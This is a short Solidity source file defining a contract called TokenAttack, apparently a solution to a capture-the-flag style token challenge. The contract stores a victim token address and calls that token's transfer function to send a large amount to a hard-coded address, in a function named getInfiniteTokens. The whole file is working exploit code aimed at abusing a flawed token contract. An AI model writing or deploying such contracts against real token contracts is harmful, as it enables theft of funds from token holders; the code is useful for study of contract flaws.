// SPDX-License-Identifier: MIT
pragma solidity ^0.8.30;

interface IToken {
    function transfer(address _to, uint256 _value) external returns (bool);
}

contract TokenAttack {
    address victim;

    constructor(address _victim) {
        victim = _victim;
    }

    function getInfiniteTokens() public {
        IToken(victim).transfer(0x551C7733E5ff92F5fFFb7d2f78D306176774D218, 10000000000000000);
    }
}